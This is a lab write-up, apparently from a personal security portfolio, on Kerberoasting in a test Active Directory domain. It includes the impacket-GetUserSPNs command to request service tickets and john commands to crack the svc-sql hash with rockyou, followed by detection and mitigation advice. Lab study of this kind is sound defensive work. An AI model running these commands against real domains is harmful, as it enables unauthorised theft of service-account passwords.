# 02 - Kerberoasting

## What It Exploits
Any authenticated domain user can request a Kerberos service ticket for any account with a Service Principal Name (SPN) set — no elevated privileges required. That ticket is encrypted with the service account's own password hash. If the password is weak, an attacker can crack it completely offline, with zero further interaction with the domain controller (and therefore very little to detect once the ticket is captured).

## Prerequisites
- Valid low-privilege domain credentials (`alice.jones`)
- A target account with an SPN set (`svc-sql`, configured in the lab build via `setspn -A MSSQLSvc/dc01.corp.local:1443 svc-sql`)
- Network access to the DC's Kerberos (88) and LDAP (389) ports

## Attack Steps

Request the ticket and save it for offline cracking:
```bash
impacket-GetUserSPNs corp.local/alice.jones:'Password@123' -dc-ip 192.168.56.10 -request -outputfile kerberoast_hashes.txt
```

Confirm the hash was captured:
```bash
cat kerberoast_hashes.txt
```
Output begins with `$krb5tgs$23$*svc-sql$CORP.LOCAL$corp.local/svc-sql*$...` — this is the crackable ticket material.

Crack it offline (CPU-only, since VirtualBox VMs have no GPU passthrough and this lab's isolated network has no internet access for OpenCL runtime packages):
```bash
john --format=krb5tgs kerberoast_hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt
john --show --format=krb5tgs kerberoast_hashes.txt
```

Result: `svc-sql`'s password was recovered from the rockyou wordlist in seconds, because the lab deliberately used a common/weak password to demonstrate the attack.

## Screenshots
![GetUserSPNs hash capture](../../screenshots/SC_06-Kerberoasting.png)
![John cracked password](../../screenshots/SC_09-Cracked_Password.png)

## Impact
An attacker with only a low-privilege domain user account (`alice.jones`) recovered the plaintext password of a service account (`svc-sql`). Depending on what that service account has access to (SQL Server, file shares, additional group memberships), this can be a direct path to further compromise — and it required no interaction with the target account itself, no lockouts triggered, and cracking happens entirely offline.

## Detection
- **Event ID 4769** (Kerberos service ticket request) — a single request is normal, but a burst of TGS requests for many different SPNs from one user/host in a short window is a strong Kerberoasting indicator.
- Requests for ticket encryption type **RC4 (etype 0x17)** are especially suspicious on a modern domain, since RC4 is legacy and Kerberoasting tools often request/force it because it's easier to crack than AES.
- No alert fires during the actual offline cracking — detection must happen at the ticket-request stage on the DC, not after.

## Mitigation
- Use long, random passwords (25+ characters) or **Group Managed Service Accounts (gMSAs)** for any account with an SPN — gMSAs use automatically rotated, unguessable passwords.
- Restrict service accounts to only the permissions they need (least privilege), so a cracked credential has limited blast radius.
- Monitor and alert on Event ID 4769 for RC4-encrypted ticket requests, and on abnormal volumes of TGS requests per user.

## Lab Notes (troubleshooting)
This attack initially failed repeatedly with `KRB_AP_ERR_SKEW (Clock skew too great)`, even after manually syncing Kali's clock to match the DC. The root cause turned out to be twofold:
1. VirtualBox Guest Additions was silently re-syncing the Kali VM's clock to the host on a timer, undoing manual `date -s` changes within seconds. Fixed by disabling host time sync via `VBoxManage setextradata <VM name> "VBoxInternal/Devices/VMMDev/0/Config/GetHostTimeDisabled" 1` (run from the host, VM powered off).
2. DC01 was set to Pacific time while Kali defaulted to Eastern — comparing local wall-clock times was misleading. Compared actual UTC time on both sides (`(Get-Date).ToUniversalTime()` on Windows, `timedatectl` / `date -u` on Kali) to find the true gap and fix it precisely.

Worth knowing if you're rebuilding this lab: check UTC time alignment first, not local time, when debugging any Kerberos error.
